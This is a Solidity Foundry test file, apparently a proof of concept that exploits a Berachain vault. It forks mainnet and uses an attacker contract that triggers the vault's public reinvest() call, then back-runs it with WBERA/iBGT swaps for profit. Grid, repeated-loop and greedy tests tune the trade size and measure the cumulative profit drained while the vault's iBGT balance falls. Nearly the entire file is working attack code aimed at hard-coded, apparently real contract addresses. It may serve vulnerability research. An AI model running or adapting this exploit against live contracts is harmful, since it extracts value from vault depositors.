// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;
import {Test, console2} from "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface ISwapRouter { struct E { address tokenIn; address tokenOut; uint24 fee; address recipient; uint256 deadline; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96; } function exactInputSingle(E calldata p) external payable returns (uint256); }
interface IVault { function reinvest() external; }
contract H5 {
    address constant WBERA = 0x6969696969696969696969696969696969696969;
    address constant IBGT  = 0xac03CABA51e17c86c921E1f6CBFBdC91F8BB2E6b;
    address constant ROUTER= 0xEd158C4b336A6FCb5B193A5570e3a571f6cbe690;
    address constant VAULT = 0x9A6125b077F1bAf6F7F4936DEDC5C2765393b867;
    function sw(address ti,address to,uint24 fee,uint256 amt) internal returns(uint256){
        return ISwapRouter(ROUTER).exactInputSingle(ISwapRouter.E({tokenIn:ti,tokenOut:to,fee:fee,recipient:address(this),deadline:block.timestamp,amountIn:amt,amountOutMinimum:0,sqrtPriceLimitX96:0}));
    }
    function backrun(uint256 y, bool doReinvest) external returns(uint256 profit){
        IERC20(WBERA).approve(ROUTER,type(uint256).max); IERC20(IBGT).approve(ROUTER,type(uint256).max);
        uint256 start=IERC20(WBERA).balanceOf(address(this));
        if(doReinvest) IVault(VAULT).reinvest();
        uint256 ib=sw(WBERA,IBGT,20000,y);
        sw(IBGT,WBERA,3000,ib);
        uint256 end=IERC20(WBERA).balanceOf(address(this));
        profit=end>start?end-start:0;
        IERC20(WBERA).transfer(msg.sender,end);
    }
}
contract BeracanaBackrunTest is Test {
    address constant WBERA=0x6969696969696969696969696969696969696969;
    address constant IBGT=0xac03CABA51e17c86c921E1f6CBFBdC91F8BB2E6b;
    address constant VAULT=0x9A6125b077F1bAf6F7F4936DEDC5C2765393b867;
    H5 h; address att=address(0xA11CE);
    function setUp() public { vm.createSelectFork("https://rpc.berachain.com", 30564265); h=new H5(); deal(WBERA,att,10000 ether); vm.prank(att); IERC20(WBERA).approve(address(h),type(uint256).max); }
    function test_backrun_grid() public {
        uint256 snap=vm.snapshotState(); uint256 bestP; uint256 bestY; uint256 bestG;
        for(uint256 k=0;k<=60;k++){
            uint256 y=0.01 ether + k*0.005 ether; // 0.01..0.31
            vm.prank(att); IERC20(WBERA).transfer(address(h),y);
            vm.prank(att); uint256 g0=gasleft();
            try h.backrun(y,true) returns(uint256 p){
                uint256 gu=g0-gasleft();
                if(p>bestP){bestP=p;bestY=y;bestG=gu;}
            } catch {}
            vm.revertToState(snap);
        }
        console2.log("BACKRUN BEST Y",bestY);
        console2.log("BACKRUN BEST PROFIT",bestP);
        console2.log("BACKRUN GAS@best",bestG);
        // also no reinvest control at y=0.1
        vm.prank(att); IERC20(WBERA).transfer(address(h),0.1 ether);
        vm.prank(att); (uint256 p0)=h.backrun(0.1 ether,false);
        console2.log("BACKRUN no-reinvest y0.1 profit",p0);
    }
    function test_backrun_loop() public {
        uint256 y=0.13 ether; uint256 cum=0; uint256 rounds=0; uint256 totalGas=0;
        for(uint256 r=1;r<=100;r++){
            vm.prank(att); IERC20(WBERA).transfer(address(h),y);
            vm.prank(att); uint256 g0=gasleft();
            try h.backrun(y,true) returns(uint256 p){
                uint256 gu=g0-gasleft();
                if(p==0){ console2.log("BACKRUN LOOP ZERO at",r); break; }
                cum+=p; totalGas+=gu; rounds=r;
                if(r%10==0){ console2.log("BRL round",r); console2.log("  cum",cum); console2.log("  vaultI",IERC20(IBGT).balanceOf(VAULT)); }
            } catch { console2.log("BACKRUN LOOP REVERT at",r); break; }
        }
        console2.log("BACKRUN ROUNDS",rounds);
        console2.log("BACKRUN CUM",cum);
        console2.log("BACKRUN TOTAL_GAS",totalGas);
        console2.log("BACKRUN FINAL VAULT",IERC20(IBGT).balanceOf(VAULT));
    }

    function test_backrun_greedy() public {
        uint256[9] memory ys=[uint256(0.05 ether),0.08 ether,0.10 ether,0.12 ether,0.135 ether,0.15 ether,0.17 ether,0.20 ether,0.25 ether];
        uint256 cum=0; uint256 totalGas=0; uint256 rounds=0;
        for(uint256 r=1;r<=60;r++){
            uint256 snap=vm.snapshotState();
            uint256 bestP=0; uint256 bestY=0;
            for(uint256 k=0;k<ys.length;k++){
                vm.prank(att); IERC20(WBERA).transfer(address(h),ys[k]);
                vm.prank(att);
                try h.backrun(ys[k],true) returns(uint256 p){ if(p>bestP){bestP=p;bestY=ys[k];} } catch {}
                vm.revertToState(snap);
            }
            if(bestP==0){ console2.log("GREEDY ZERO at",r); break; }
            vm.prank(att); IERC20(WBERA).transfer(address(h),bestY);
            vm.prank(att);
            uint256 g0=gasleft();
            (uint256 p)=h.backrun(bestY,true);
            uint256 gu=g0-gasleft();
            cum+=p; totalGas+=gu; rounds=r;
            if(r<=3 || r%10==0){ console2.log("GR r",r); console2.log("  bestY",bestY); console2.log("  p",p); console2.log("  cum",cum); console2.log("  vaultI",IERC20(IBGT).balanceOf(VAULT)); }
        }
        console2.log("GREEDY ROUNDS",rounds);
        console2.log("GREEDY CUM",cum);
        console2.log("GREEDY GAS",totalGas);
    }

}
